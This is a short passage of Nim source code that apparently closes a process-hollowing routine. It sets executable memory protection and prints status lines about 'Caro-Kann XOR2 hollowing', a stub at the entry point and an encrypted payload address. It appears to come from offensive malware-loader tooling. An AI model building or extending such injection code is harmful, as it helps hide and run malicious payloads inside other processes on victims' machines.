                             PAGE_EXECUTE_READ, addr tmpProt5) == 0:
            return false

        when defined(VERBOSE):
          echo "[+] Caro-Kann XOR2 hollowing complete"
          echo &"[*] Stub at entry point: {cast[int](entrypointAddress):#x}"
          echo &"[*] Encrypted payload at: {cast[int](payloadAddr):#x}"

        return true

